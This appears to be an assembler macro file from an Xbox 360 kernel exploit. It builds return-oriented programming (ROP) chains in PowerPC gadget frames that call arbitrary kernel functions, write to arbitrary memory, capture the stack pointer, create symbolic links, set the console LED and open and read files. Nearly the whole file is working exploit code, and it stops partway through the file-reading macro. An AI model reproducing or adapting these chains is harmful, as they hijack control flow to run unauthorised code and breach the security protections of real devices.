

# Notes:
#   - All macros have a common pro/epilogue where the caller must transition in/out using the
#       __restgprlr_31 gadget.
#
#   - Care must be taken when passing macro arguments as they work via text replacement and using things like
#       local labels can quickly become a problem if the macro uses (or calls another macro that uses) the same
#       local label.
#
#       The following line demonstrates this problem (MEMCPY_CIPHER_TEXT has it's own local label '1'):
#
#           1:      MEMCPY_CIPHER_TEXT ..., 1b - _second_stage_chain_start
#
#       There's no easy way to work around this (because the GCC assembler is a massive piece of shit) so you'll have
#       to get creative. One such solution is to create a variable and assign it before calling the macro and use the
#       variable as a parameter:
#
#               _memcpy_cipher_text_offset_1 = 1f - _second_stage_chain_start
#           1:      MEMCPY_CIPHER_TEXT ..., _memcpy_cipher_text_offset_1
#
#       Keep in mind this ONLY works once, trying to reuse _memcpy_cipher_text_offset_1 and assign it another value later
#       on (say for a second invocation of the MEMCPY_CIPHER_TEXT macro) will cause ALL instances of its use to be updated
#       as well. Really good shit I know, can't expect anything less from GNU software...



###########################################################
# void CALL_FUNC
#
###########################################################
.macro CALL_FUNC label, func, R3H=cf_r3_def, R3L=cf_r3_def, R4H=cf_r4_def, R4L=cf_r4_def, R5H=cf_r5_def, R5L=cf_r5_def, R6H=cf_r6_def, R6L=cf_r6_def, R7H=cf_r7_def, R7L=cf_r7_def, R8H=cf_r8_def, R8L=cf_r8_def

.ifdef RETAIL_BUILD
	
		###########################################################
        # Gadget N: prologue
        #
        #   addi    r1, r1, 0x60
        #   lwz     r12, -0x8(r1)
        #   mtlr    r12
        #   ld      r31, -0x10(r1)
        #   blr
        ###########################################################
        .fill   0x50, 1, 0x00
        .long   0x00000000, __restgprlr_31		# r31 - function to call for call_func_preload gadget
        .long   mr_r31_to_r11              		# lr
        .long   0x00000000

		###########################################################
        # Gadget N: load r11 with call address
        #
        #   mr      r11, r31
		#   mr      r3, r11
		#   addi    r1, r1, 0x70
		#   lwz     r12, -8(r1)
		#   mtlr    r12
		#   ld      r30, -0x18(r1)
		#   ld      r31, -0x10(r1)
		#   blr
        ###########################################################
		.fill 	0x58, 1, 0x00
		.long	0x30303030, 0x30303030		# r30
		.long   0x31313131, 0x31313131		# r31
        .long   __restgprlr_25              # lr
        .long   0x00000000
		
		###########################################################
        # Gadget N: setup registers for function call
        #
        #	addi	r1, r1, 0x90
		#	b		__restgprlr_25
        ###########################################################
		.fill 	0x50, 1, 0x00

	# Note the space before the colon is required for this to assemble correctly.
	\label :
	
		.long	\R8H, \R8L						# r25 - r8
		.long	\R7H, \R7L						# r26 - r7
		.long	\R6H, \R6L						# r27 - r6
		.long	\R5H, \R5L						# r28 - r5
		.long	\R4H, \R4L						# r29 - r4
		.long	0x30303030, 0x30303030			# r30
		.long	\R3H, \R3L						# r31 - r3
		.long	call_func_preload				# lr
		.long	0x00000000
		
		###########################################################
        # Gadget N: preload argument registers for function call
        #
        #	mr		r8, r25
		#	mr		r7, r26
		#	mr		r6, r27
		#	mr		r5, r28
		#	mr		r4, r29
		#	mr		r3, r31
		#	mtctr	r11
		#	bctrl
        ###########################################################
		
		###########################################################
        # Gadget N:
        #
        #   addi    r1, r1, 0x60
        #   lwz     r12, -0x8(r1)
        #   mtlr    r12
        #   ld      r31, -0x10(r1)
        #   blr
        ###########################################################
        .fill   0x50, 1, 0x00
		.long	0x00000000, \func		# r31 - address of function to call
		.long	call_func_dispatch		# lr
		.long	0x00000000
	
.else

		###########################################################
        # Gadget N: prologue
        #
        #   addi    r1, r1, 0x60
        #   lwz     r12, -0x8(r1)
        #   mtlr    r12
        #   ld      r31, -0x10(r1)
        #   blr
        ###########################################################
        .fill   0x50, 1, 0x00
        .long   0x00000000, __restgprlr_31		# r31 - function to call for call_func_preload gadget
        .long   mr_r31_to_r11              		# lr
        .long   0x00000000

		###########################################################
        # Gadget N: load r11 with call address
        #
        #   mr      r11, r31
		#   mr      r3, r11
		#   addi    r1, r1, 0x70
		#   lwz     r12, -8(r1)
		#   mtlr    r12
		#   ld      r30, -0x18(r1)
		#   ld      r31, -0x10(r1)
		#   blr
        ###########################################################
		.fill 	0x58, 1, 0x00
		.long	0x30303030, 0x30303030		# r30
		.long   0x31313131, 0x31313131		# r31
        .long   __restgprlr_24              # lr
        .long   0x00000000
		
		###########################################################
        # Gadget N: setup registers for function call
        #
        #	addi	r1, r1, 0xA0
		#	b		__restgprlr_24
        ###########################################################
		.fill 	0x58, 1, 0x00

	# Note the space before the colon is required for this to assemble correctly.
	\label :
	
		.long	\R8H, \R8L						# r24 - r8
		.long	0x25252525, 0x25252525			# r25
		.long	0x26262626, 0x26262626			# r26
		.long	0x27272727, 0x27272727			# r27
		.long	\R7H, \R7L						# r28 - r7
		.long	\R6H, \R6L						# r29 - r6
		.long	\R5H, \R5L						# r30 - r5
		.long	\R4H, \R4L						# r31 - r4
		.long	call_func_preload				# lr
		.long	0x00000000
		
		###########################################################
        # Gadget N: preload argument registers for function call
        #
        #	mr		r8, r24
		#	mr		r7, r28
		#	mr		r6, r29
		#	mr		r5, r30
		#	mr		r4, r31
		#	addi	r3, r1, 0x50
		#	mtctr	r11
		#	bctrl
        ###########################################################
		
		###########################################################
        # Gadget N:
        #
        #   addi    r1, r1, 0x60
        #   lwz     r12, -0x8(r1)
        #   mtlr    r12
        #   ld      r31, -0x10(r1)
        #   blr
        ###########################################################
        .fill   0x50, 1, 0x00
		.long	\R3H, \R3L				# r31 - r3
		.long	mr_r31_to_r3			# lr
		.long	0x00000000
		
		###########################################################
        # Gadget N:
        #
        #   mr      r3, r31
		#   addi    r1, r1, 0x70
		#   lwz     r12, -8(r1)
		#   mtlr    r12
		#   ld      r31, -0x10(r1)
		#   blr
        ###########################################################
		.fill 	0x60, 1, 0x00
		.long	0x00000000, \func		# r31 - function to call
		.long	call_func_dispatch		# lr
		.long	0x00000000

.endif
		
		###########################################################
        # Gadget N: dispatch function call
        #
        #	mtctr	r31
		#	bctrl
		#	addi	r1, r1, 0x60
		#	lwz		r12, -8(r1)
		#	mtlr	r12
		#	ld		r31, -0x10(r1)
		#	blr
        ###########################################################
		
			# This gadget doubles as the epilogue.

.endm

###########################################################
# void LOAD_ADD_STORE(addr, constant)
#
#   Reads the 32-bit integer at addr, adds constant to it, and stores the result back.
#
#   Effectively performs the following:
#
#       *(unsigned int*)addr += constant
#
###########################################################
.macro LOAD_ADD_STORE addr, constant

        ###########################################################
        # Gadget N: prologue
        #
        #   addi    r1, r1, 0x60
        #   lwz     r12, -0x8(r1)
        #   mtlr    r12
        #   ld      r31, -0x10(r1)
        #   blr
        ###########################################################
		.fill   0x50, 1, 0x00
        .long   0x00000000, __restgprlr_31  # r31 - address of function to call below
        .long   mr_r31_to_r11        		# lr
        .long   0x00000000
		
		###########################################################
        # Gadget N: 
        #
        #   mr      r11, r31
		#   mr      r3, r11
		#   addi    r1, r1, 0x70
		#   lwz     r12, -8(r1)
		#   mtlr    r12
		#   ld      r30, -0x18(r1)
		#   ld      r31, -0x10(r1)
		#   blr
        ###########################################################
		
.ifdef RETAIL_BUILD

		.fill   0x58, 1, 0x00
		.long	0x30303030, 0x30303030
        .long   0x31313131, 0x31313131  	# r31
        .long   __restgprlr_29        		# lr
		.long   0x00000000
		
		###########################################################
        # Gadget N:
        #
        #	addi  	r1, r1, 0x70
		#	b 		__restgprlr_29
        ###########################################################
		.fill 	0x50, 1, 0x00
		.long	0x00000000, \constant		# r29 - constant to add
		.long	0x30303030, 0x30303030		# r30
		.long   0x31313131, 0x31313131  	# r31
		.long   call_func_preload_r4        # lr
        .long   0x00000000

		###########################################################
        # Gadget N: setup r4 with the constant value
        #
        #	mr		r4, r29
		#	mr		r3, r31
		#	mtctr	r11
		#	bctrl
        ###########################################################

.else
		.fill   0x58, 1, 0x00
		.long	0x30303030, 0x30303030
        .long   0x00000000, \constant  		# r31 - constant to add
        .long   call_func_preload_r4        # lr
        .long   0x00000000
		
		###########################################################
        # Gadget N: setup r4 with the constant value
        #
        #	mr		r4, r31
		#	addi	r3, r1, 0x50
		#	mtctr	r11
		#	bctrl
        ###########################################################
		
.endif
		
		###########################################################
        # Gadget N: __restgprlr_31
        #
        #   addi    r1, r1, 0x60
        #   lwz     r12, -0x8(r1)
        #   mtlr    r12
        #   ld      r31, -0x10(r1)
        #   blr
        ###########################################################
        .fill   0x50, 1, 0x00
        .long   0x00000000, \addr - 0x2EE8  # r31 - address value -0x2EE8 for displacement in load-add-store gadget
        .long   mr_r31_to_r11               # lr
        .long   0x00000000
        
        ###########################################################
        # Gadget N: move addr value into r11
        #
        #   mr      r11, r31
        #   mr      r3, r11
        #   addi    r1, r1, 0x70
        #   lwz     r12, -8(r1)
        #   mtlr    r12
        #   ld      r30, -0x18(r1)
        #   ld      r31, -0x10(r1)
        #   blr
        ###########################################################
        .fill   0x58, 1, 0x00
        .long   0x30303030, 0x30303030              		# r30
        .long   0x00000000, load_add_store_r3_r4_on_r11     # r31 - address of function to call
        .long   call_func_dispatch                    		# lr
        .long   0x00000000
		
		###########################################################
        # Gadget N: call load add store gadget
        #
		#	mtctr	r31
		#	bctrl
		#	addi	r1, r1, 0x60
		#	lwz		r12, -8(r1)
		#	mtlr	r12
		#	ld		r31, -0x10(r1)
		#	blr
		###########################################################
		
			# This gadget doubles as the epilogue.
		
		###########################################################
        # Gadget N:
        #
		#	lwz		r3, 0x2EE8(r11)
		#	add		r10, r3, r4
		#	stw		r10, 0x2EE8(r11)
		#	blr
		###########################################################

.endm

###########################################################
# void GET_STACK_PTR(scratch_addr)
#
#   TODO
#
###########################################################
.macro GET_STACK_PTR scratch_addr

        ###########################################################
        # Gadget N: prologue
        #
        #   addi    r1, r1, 0x60
        #   lwz     r12, -0x8(r1)
        #   mtlr    r12
        #   ld      r31, -0x10(r1)
        #   blr
        ###########################################################
        .fill   0x50, 1, 0x00
        .long   0x00000000, __restgprlr_31     	# r31 - gadget address to branch to
        .long   mr_r31_to_r3              		# lr
        .long   0x00000000
		
		###########################################################
        # Move gadget address into r3
        #
        #   mr      r3, r31
		#   addi    r1, r1, 0x70
		#   lwz     r12, -8(r1)
		#   mtlr    r12
		#   ld      r31, -0x10(r1)
		#   blr
        ###########################################################
		.fill 	0x60, 1, 0x00
		.long	0x31313131, 0x31313131		# r31
		.long	mr_r3_to_r10				# lr
		.long	0x00000000
		
		###########################################################
        # Move gadget address into r10
        #
        #	mr		r10, r3
		#	mr		r3, r10
		#	addi	r1, r1, 0x60
		#	lwz		r12, -0x8(r1)
		#	mtlr	r12
		#	blr
        ###########################################################
		.fill 	0x58, 1, 0x00
		.long	mr_r1_to_r4		# lr
		.long	0x00000000
		
		###########################################################
        # Move stack pointer into r4
        #
        #	mr		r4, r1
		#	mtctr	r10
		#	mtlr	r11
		#	bctr
        ###########################################################
		
		###########################################################
        # Setup for next gadget
        #
        #   addi    r1, r1, 0x60
		#   lwz     r12, -0x8(r1)
		#   mtlr    r12
		#   ld      r31, -0x10(r1)
		#   blr
        ###########################################################
		.fill 	0x50, 1, 0x00
		.long	0x00000000, \scratch_addr		# r31 - address to store stack pointer to
		.long	mr_r31_to_r3					# lr
		.long	0x00000000
		
		###########################################################
        # Move scratch address into r3
        #
        #   mr      r3, r31
		#   addi    r1, r1, 0x70
		#   lwz     r12, -8(r1)
		#   mtlr    r12
		#   ld      r31, -0x10(r1)
		#   blr
        ###########################################################
		.fill 	0x60, 1, 0x00
		.long	0x00000000, stw_r4_on_r3		# r31 - gadget address to call
		.long	call_func_dispatch				# lr
		.long	0x00000000
		
		###########################################################
        # Call stw gadget
        #
		#	mtctr	r31
		#	bctrl
		#	addi	r1, r1, 0x60
		#	lwz		r12, -8(r1)
		#	mtlr	r12
		#	ld		r31, -0x10(r1)
		#	blr
		###########################################################
		
		###########################################################
        # Store stack pointer to scratch address
        #
		#	stw		r4, 8(r3)
		#	blr
		###########################################################
        
        ###########################################################
        # Gadget N: offset stack pointer to point to next gadget after this macro
        #
        ###########################################################
1:
        LOAD_ADD_STORE \scratch_addr, 0x60 + 0x70 + 0x60 + (1f - 1b) + 0x60     	# 0x60 for __restgprlr_31, 0x70 for mr_r31_to_r3, 0x60 for call_func_dispatch, 0x60 for epilogue
1:
        
        ###########################################################
        # Gadget N: epilogue to be implemented by the caller
        #
        #   addi    r1, r1, 0x60
        #   lwz     r12, -0x8(r1)
        #   mtlr    r12
        #   ld      r31, -0x10(r1)
        #   blr
        ###########################################################

.endm

###########################################################
# void WRITE_PTR_TO_GADGET_DATA(scratch_addr, base_addr, offset, ptr_val)
#
#   Writes the value contained at ptr_val to the address pointed to by base_addr + offset. Requires
#   a scratch buffer pointed to by scratch_addr.
#
#   Effectively performs the following:
#
#       *(void*)(base_addr + offset) = *ptr_val
#
###########################################################
.macro WRITE_PTR_TO_GADGET_DATA scratch_addr, base_addr, offset, ptr_val

        ###########################################################
        # Gadget N: prologue
        #
        #   addi    r1, r1, 0x60
        #   lwz     r12, -0x8(r1)
        #   mtlr    r12
        #   ld      r31, -0x10(r1)
        #   blr
        ###########################################################
        .fill   0x50, 1, 0x00
        .long   0x00000000, \base_addr - lwz_r3_off_r3_disp     # r31 - base_addr value
        .long   mr_r31_to_r3              						# lr
        .long   0x00000000
		
		###########################################################
        # Gadget N: load base_addr into r3
        #
		#   mr      r3, r31
		#   addi    r1, r1, 0x70
		#   lwz     r12, -8(r1)
		#   mtlr    r12
		#   ld      r31, -0x10(r1)
		#   blr
        ###########################################################
		.fill 	0x60, 1, 0x00
		.long	0x00000000, lwz_r3_off_r3		# r31 - address of function to call
		.long	call_func_dispatch				# lr
		.long	0x00000000
		
		###########################################################
        # Gadget N: 
        #
		#	mtctr	r31
		#	bctrl
		#	addi	r1, r1, 0x60
		#	lwz		r12, -8(r1)
		#	mtlr	r12
		#	ld		r31, -0x10(r1)
		#	blr
        ###########################################################
		.fill 	0x50, 1, 0x00
		.long	0x00000000, \scratch_addr		# r31 - scratch address to store base address value at
		.long	stw_r3							# lr
		.long	0x00000000
		
		###########################################################
        # Gadget N: deref base_addr
        #
		#	lwz		r3, 0x24(r3)
		#	blr
        ###########################################################
		
		###########################################################
        # Gadget N: write base_addr value into scratch_addr
        #
		#   stw     r3, 0(r31)
		#   addi    r1, r1, 0x60
		#   lwz     r12, -0x8(r1)
		#   mtlr    r12
		#   ld      r31, -0x10(r1)
		#   blr
        ###########################################################
		
        ###########################################################
        # Gadget N: adjust base_addr by offset
        #
        ###########################################################
        LOAD_ADD_STORE \scratch_addr, \offset
        .fill   0x50, 1, 0x00
        .long   0x00000000, \ptr_val            # r31 - pointer to dereference
        .long   mr_r31_to_r3                    # lr
        .long   0x00000000
		
		###########################################################
        # Gadget N: move pointer into r3
        #
		#   mr      r3, r31
		#   addi    r1, r1, 0x70
		#   lwz     r12, -8(r1)
		#   mtlr    r12
		#   ld      r31, -0x10(r1)
		#   blr
        ###########################################################
		.fill 	0x60, 1, 0x00
		.long	0x00000000, lwz_r11_off_r3		# r31 - address of function to call
		.long	call_func_dispatch				# lr
		.long	0x00000000
		
		###########################################################
        # Gadget N:
        #
		#	mtctr	r31
		#	bctrl
		#	addi	r1, r1, 0x60
		#	lwz		r12, -8(r1)
		#	mtlr	r12
		#	ld		r31, -0x10(r1)
		#	blr
        ###########################################################
		.fill 	0x50, 1, 0x00
		.long	0x00000000, \scratch_addr - lwz_r3_off_r3_disp		# r31 - 
		.long	mr_r31_to_r3
		.long	0x00000000
		
		###########################################################
        # Gadget N: dereference pointer into r11
        #
		#	lwz		r11, 0(r3)
		#	extrwi	r3, r11, 1,10
		#	blr
        ###########################################################
		
		###########################################################
        # Gadget N: move scratch pointer to destination address into r3
        #
		#   mr      r3, r31
		#   addi    r1, r1, 0x70
		#   lwz     r12, -8(r1)
		#   mtlr    r12
		#   ld      r31, -0x10(r1)
		#   blr
        ###########################################################
		.fill 	0x60, 1, 0x00
		.long	0x00000000, lwz_r3_off_r3			# r31 - address of function to call
		.long	call_func_dispatch					# lr
		.long	0x00000000
		
		###########################################################
        # Gadget N:
        #
		#	mtctr	r31
		#	bctrl
		#	addi	r1, r1, 0x60
		#	lwz		r12, -8(r1)
		#	mtlr	r12
		#	ld		r31, -0x10(r1)
		#	blr
        ###########################################################
		.fill 	0x50, 1, 0x00
        .long   0x00000000, stw_r11_on_r3      		# r31 - address of function to call
        .long   call_func_dispatch                 	# lr
        .long   0x00000000
		
		###########################################################
        # Gadget N: read destination address from scratch
        #
		#	lwz		r3, 0x24(r3)
		#	blr
        ###########################################################
		
		###########################################################
        # Gadget N:
        #
		#	mtctr	r31
		#	bctrl
		#	addi	r1, r1, 0x60
		#	lwz		r12, -8(r1)
		#	mtlr	r12
		#	ld		r31, -0x10(r1)
		#	blr
        ###########################################################
		
			# This gadget also acts as the epilogue.
		
		###########################################################
        # Gadget N: store pointer value to destination address
        #
		#	stw		r11, 0(r3)
		#	blr
        ###########################################################

.endm

###########################################################
# void WRITE_PTR_TO_ADDR(addr, ptr_val)
#
#   Writes the value contained at ptr_val to the address addr.
#
###########################################################
.macro WRITE_PTR_TO_ADDR addr, ptr_val

        ###########################################################
        # Gadget N: prologue
        #
        #   addi    r1, r1, 0x60
        #   lwz     r12, -0x8(r1)
        #   mtlr    r12
        #   ld      r31, -0x10(r1)
        #   blr
        ###########################################################
        .fill   0x50, 1, 0x00
55:        .long   0x00000000, \ptr_val - lwz_r3_off_r3_disp 		# r31 - address to dereference
        .long   mr_r31_to_r3              						# lr
        .long   0x00000000
		
		###########################################################
        # Move ptr_val into r3
        #
        #   mr      r3, r31
		#   addi    r1, r1, 0x70
		#   lwz     r12, -8(r1)
		#   mtlr    r12
		#   ld      r31, -0x10(r1)
		#   blr
        ###########################################################
		.fill 	0x60, 1, 0x00
		.long	0x00000000, lwz_r3_off_r3		# r31 - gadget address to call
		.long	call_func_dispatch				# lr
		.long	0x00000000
		
		###########################################################
        # Call pointer dereference gadget
        #
        #	mtctr	r31
		#	bctrl
		#	addi	r1, r1, 0x60
		#	lwz		r12, -8(r1)
		#	mtlr	r12
		#	ld		r31, -0x10(r1)
		#	blr
        ###########################################################
		.fill 	0x50, 1, 0x00
		.long	0x00000000, \addr		# r31 - address to store ptr_val at
		.long	stw_r3					# lr
		.long	0x00000000
		 
		###########################################################
        # Dereference ptr_val into r3
        #
        #	lwz		r3, 0x24(r3)
		#	blr
        ###########################################################
		
		###########################################################
        # Store ptr_val into addr
        #
        #   stw     r3, 0(r31)
		#   addi    r1, r1, 0x60
		#   lwz     r12, -0x8(r1)
		#   mtlr    r12
		#   ld      r31, -0x10(r1)
		#   blr
        ###########################################################
		
			# This gadget doubles as the epilogue.

.endm

###########################################################
# void WRITE_CONSTANT_TO_ADDRESS(addr, const_val)
#
#   Writes const_val to the address addr.
#
###########################################################
.macro WRITE_CONSTANT_TO_ADDRESS addr, const_val

		###########################################################
		# Gadget N: prologue
		#
		#	addi	r1, r1, 0x60
		#	lwz		r12, -0x8(r1)
		#	mtlr	r12
		#	ld		r31, -0x10(r1)
		#	blr
		###########################################################
		.fill	0x50, 1, 0x00
		.long	0x00000000, \const_val		# r31
        .long   mr_r31_to_r3            	# lr
		.long	0x00000000
		
		###########################################################
		# Load constant value into r3
		#
		# 	mr		r3, r31
		#	addi	r1, r1, 0x70
		#	lwz		r12, -8(r1)
		#	mtlr	r12
		#	ld		r31, -0x10(r1)
		#	blr
		###########################################################
		.fill 	0x60, 1, 0x00
55:		.long	0x00000000, \addr		# r31 - address to store constant at
		.long	stw_r3					# lr
		.long	0x00000000
		
		###########################################################
		# Store constant value to address
		#
		#   stw     r3, 0(r31)
		#   addi    r1, r1, 0x60
		#   lwz     r12, -0x8(r1)
		#   mtlr    r12
		#   ld      r31, -0x10(r1)
		#   blr
		###########################################################
		
			# This gadget doubles as the epilogue.

.endm

###########################################################
# void DBG_BREAK()
#
#   Triggers a break point.
#
###########################################################
.macro DBG_BREAK

        ###########################################################
        # Gadget N: prologue
        #
        #   addi    r1, r1, 0x60
        #   lwz     r12, -0x8(r1)
        #   mtlr    r12
        #   ld      r31, -0x10(r1)
        #   blr
        ###########################################################
        .fill   0x50, 1, 0x00
        .long   0x00000000, DbgBreakPoint           # r31 - function address
        .long   call_func_dispatch                  # lr
        .long   0x00000000
        
        ###########################################################
        # Gadget N: call DbgBreakPoint
        #
        #	mtctr	r31
		#	bctrl
		#	addi	r1, r1, 0x60
		#	lwz		r12, -8(r1)
		#	mtlr	r12
		#	ld		r31, -0x10(r1)
		#	blr
        ###########################################################
        .fill   0x50, 1, 0x00
        .long   0x31313131, 0x31313131              # r31
        .long   __restgprlr_31                      # lr
        .long   0x00000000
        
        ###########################################################
        # Gadget N: epilogue to be implemented by the caller
        #
        #   addi    r1, r1, 0x60
        #   lwz     r12, -0x8(r1)
        #   mtlr    r12
        #   ld      r31, -0x10(r1)
        #   blr
        ###########################################################

.endm

###########################################################
# void DBG_BREAK_WITH_STATUS(ULONG status)
#
#   Triggers a break point.
#
###########################################################
.macro DBG_BREAK_WITH_STATUS status=0

        ###########################################################
        # Gadget N: prologue
        #
        #   addi    r1, r1, 0x60
        #   lwz     r12, -0x8(r1)
        #   mtlr    r12
        #   ld      r31, -0x10(r1)
        #   blr
        ###########################################################
		.fill   0x50, 1, 0x00
        .long   0x00000000, \status     	# r31 - status value
        .long   mr_r31_to_r3          		# lr
        .long   0x00000000
		
		###########################################################
        # Load r3 with the status value
        #
        #   mr      r3, r31
		#   addi    r1, r1, 0x70
		#   lwz     r12, -8(r1)
		#   mtlr    r12
		#   ld      r31, -0x10(r1)
		#   blr
        ###########################################################
        .fill   0x60, 1, 0x00
        .long   0x00000000, DbgBreakPoint           # r31 - function address
        .long   call_func_dispatch                  # lr
        .long   0x00000000
        
        ###########################################################
        # Gadget N: call DbgBreakPoint
        #
        #	mtctr	r31
		#	bctrl
		#	addi	r1, r1, 0x60
		#	lwz		r12, -8(r1)
		#	mtlr	r12
		#	ld		r31, -0x10(r1)
		#	blr
        ###########################################################
        .fill   0x50, 1, 0x00
        .long   0x31313131, 0x31313131              # r31
        .long   __restgprlr_31                      # lr
        .long   0x00000000
        
        ###########################################################
        # Gadget N: epilogue to be implemented by the caller
        #
        #   addi    r1, r1, 0x60
        #   lwz     r12, -0x8(r1)
        #   mtlr    r12
        #   ld      r31, -0x10(r1)
        #   blr
        ###########################################################

.endm

###########################################################
# void CREATE_SYMLINK(const char* mount, const char* path)
#
#   Creates a symbolic link from mount to path.
#
###########################################################
.macro CREATE_SYMLINK mount, path
    
        ###########################################################
        # Gadget N: prologue
        #
        #   addi    r1, r1, 0x60
        #   lwz     r12, -0x8(r1)
        #   mtlr    r12
        #   ld      r31, -0x10(r1)
        #   blr
        ###########################################################
        #.fill   0x50, 1, 0x00
        #.long   0x31313131, 0x31313131              # r31
        #.long   __restgprlr_31                      # lr
        #.long   0x00000000
		
		###########################################################
        # Gadget N: call ObCreateSymbolicLink and create the mapping
        #
		#	r3 = pointer to mount path ANSI_STRING structure
		#	r4 = pointer to device path ANSI_STRING structure
		###########################################################
		CALL_FUNC 111, ObCreateSymbolicLink, R3H=0, R3L=\mount, R4H=0, R4L=\path
        
        ###########################################################
        # Gadget N: epilogue to be implemented by the caller
        #
        #   addi    r1, r1, 0x60
        #   lwz     r12, -0x8(r1)
        #   mtlr    r12
        #   ld      r31, -0x10(r1)
        #   blr
        ###########################################################
    
.endm

.set LED_COLOR_RED_1,           0x01
.set LED_COLOR_RED_2,           0x02
.set LED_COLOR_RED_3,           0x04
.set LED_COLOR_RED_4,           0x08
.set LED_COLOR_FULL_RED,		0x0F
.set LED_COLOR_GREEN_1,         0x10
.set LED_COLOR_GREEN_2,         0x20
.set LED_COLOR_GREEN_3,         0x40
.set LED_COLOR_GREEN_4,         0x80
.set LED_COLOR_FULL_GREEN,		0xF0
.set LED_COLOR_FULL_ORANGE,		0xFF

###########################################################
# void SET_LED(int color)
#
#   Sets the ring of light LED color to the value specified. Note that slim consoles only
#   have green LEDs in the RoL and using red or orange color values will illuminate as green.
#
###########################################################
.macro SET_LED color

        ###########################################################
        # Gadget N: prologue
        #
        #   addi    r1, r1, 0x60
        #   lwz     r12, -0x8(r1)
        #   mtlr    r12
        #   ld      r31, -0x10(r1)
        #   blr
        ###########################################################
        .fill   0x50, 1, 0x00
        .long   0x00000000, 0x99FF0000 | ((\color & 0xFF) << 8)     # r31 - color command value
        .long   mr_r31_to_r3                      					# lr
        .long   0x00000000
		
		###########################################################
        # Gadget N: setup for led override command
        #
        # 	mr		r3, r31
		#	addi	r1, r1, 0x70
		#	lwz		r12, -8(r1)
		#	mtlr	r12
		#	ld		r31, -0x10(r1)
		#	blr
        ###########################################################
		.fill 	0x60, 1, 0x00
		.long   0x00000000, smc_command_buffer                      # r31 - address of command buffer
		.long	stw_r3												# lr
		.long	0x00000000
        
        ###########################################################
        # Gadget N: write led color override command to smc command buffer
        #
        #	stw		r3, 0(r31)
		#	addi	r1, r1, 0x60
		#	lwz		r12, -0x8(r1)
		#	mtlr	r12
		#	ld		r31, -0x10(r1)
		#	blr
        ###########################################################
        .fill 	0x50, 1, 0x00
        .long   0x31313131, 0x31313131              # r31
        .long   __restgprlr_31                      # lr
        .long   0x00000000
		
		###########################################################
        # Gadget N: call HalSendSMCMessage
        #
		#	r3 = command buffer address
		#	r4 = response = false
		###########################################################
		CALL_FUNC 111, HalSendSMCMessage, R3H=0, R3L=smc_command_buffer, R4H=0, R4L=0
        
        ###########################################################
        # Gadget N: epilogue to be implemented by the caller
        #
        #   addi    r1, r1, 0x60
        #   lwz     r12, -0x8(r1)
        #   mtlr    r12
        #   ld      r31, -0x10(r1)
        #   blr
        ###########################################################

.endm

###########################################################
# void READ_FILE(const char* file_name, void** buffer_ptr, void* base_addr, int offset)
#
#   Reads the contents of file_name and stores it into the address pointed to by buffer_ptr. The buffer
#   must be large enough to hold contents of the entire file. The base_addr
#   pointer is the base address of the ROP chain buffer containing this gadget, and offset is the offset
#   of this gadget from the start of the ROP chain buffer.
#
###########################################################
.macro READ_FILE file_name, buffer_ptr, base_addr, offset

    read_file_base_addr = .
	
		.error "READ_FILE macro needs to be updated"

        ###########################################################
        # Gadget N: prologue
        #
        #   addi    r1, r1, 0x60
        #   lwz     r12, -0x8(r1)
        #   mtlr    r12
        #   ld      r31, -0x10(r1)
        #   blr
        ###########################################################
        .fill   0x50, 1, 0x00
        .long   0x31313131, 0x31313131              # r31
        .long   __restgprlr_31                      # lr
        .long   0x00000000
        
        ###########################################################
        # Gadget N: write the value contained in buffer_ptr to the ReadFile gadget below
        #
        ###########################################################
        WRITE_PTR_TO_GADGET_DATA read_file_scratch, \base_addr, \offset + ((2f + cf_r4_offset) - read_file_base_addr), \buffer_ptr
		
		###########################################################
        # Gadget N: pre-load r3-r7 with argument values, this is required because some xam files (mainly 17559 retail)
		#	will use r7 directly instead of r27 for an initial parameter check. If we don't pre-load r7 the check will
		#	fail and CreateFileA will return an error code.
        #
        ###########################################################
		CALL_FUNC 4, blr_nop, R3H=0, R3L=\file_name, R4H=0, R4L=0x80000000, R5H=0, R5L=0x00000001, R6H=0, R6L=0, R7H=0, R7L=0x00000003
        .fill   0x50, 1, 0x00
        .long   0x31313131, 0x31313131              # r31
        .long   __restgprlr_26                      # lr
        .long   0x00000000
        
        ###########################################################
        # Gadget N: setup for CreateFile call
        #
        #   addi    r1, r1, 0x90
        #   b       __restgprlr_26
        ###########################################################
        .fill   0x58, 1, 0x00
        .long   0x00000000, 0x00000001  # r26 - FILE_SHARE_READ
        .long   0x00000000, 0x00000003  # r27 - OPEN_EXISTING
        .long   0x00000000, 0x80000000  # r28 - GENERIC_READ
        .long   0x00000000, \file_name  # r29 - file path
        .long   0x30303030, 0x30303030  # r30
        .long   0x00000000, 0x00000080  # r31 - FILE_ATTRIBUTE_NORMAL
        .long   CreateFileA + 0x20      # lr - overshoot CreateFile prologue
        .long   0x00000000
        
        ###########################################################
        # Gadget N: CreateFile
        #
        #   addi      r1, r1, 0xC0
        #   b         __restgprlr_26
        ###########################################################
        .fill   0x88, 1, 0x00
        .long   0x26262626, 0x26262626                  # r26
        .long   0x27272727, 0x27272727                  # r27
        .long   0x28282828, 0x28282828                  # r28
        .long   0x29292929, 0x29292929                  # r29
        .long   0x30303030, 0x30303030                  # r30
        .long   0x00000000, read_file_handle            # r31 - address to store file handle at
        .long   stw_r3                                  # lr
        .long   0x00000000
        
        ###########################################################
        # Gadget N: store file handle
        #
        #   stw     r3, 0(r31)
        #   addi    r1, r1, 0x60
        #   lwz     r12, -0x8(r1)
        #   mtlr    r12
        #   ld      r31, -0x10(r1)
        #   blr
        ###########################################################
        
        ###########################################################
        # Gadget N: write file handle into gadgets below
        #
        ###########################################################
        WRITE_PTR_TO_GADGET_DATA read_file_scratch, \base_addr, \offset + ((1f + cf_r3_offset) - read_file_base_addr), read_file_handle
        WRITE_PTR_TO_GADGET_DATA read_file_scratch, \base_addr, \offset + ((2f + cf_r3_offset) - read_file_base_addr), read_file_handle
        WRITE_PTR_TO_GADGET_DATA read_file_scratch, \base_addr, \offset + ((3f + cf_r3_offset) - read_file_base_addr), read_file_handle
		
		###########################################################
        # Gadget N: call GetFileSize
        #
		#	r3 = file handle (set by previous gadgets)
		#	r4 = file size high = NULL
		###########################################################
		CALL_FUNC 1, GetFileSize, R3H=0, R3L=0x41414141, R4H=0, R4L=0
		.fill   0x50, 1, 0x00
        .long   0x00000000, read_file_size              # r31 - address to store file size at
        .long   stw_r3                                  # lr
        .long   0x00000000
        
        ###########################################################
        # Gadget N: setup for GetFileSize call
        #
        #   stw     r3, 0(r31)
        #   addi    r1, r1, 0x60
        #   lwz     r12, -0x8(r1)
        #   mtlr    r12
        #   ld      r31, -0x10(r1)
        #   blr
        ###########################################################
        
        ###########################################################
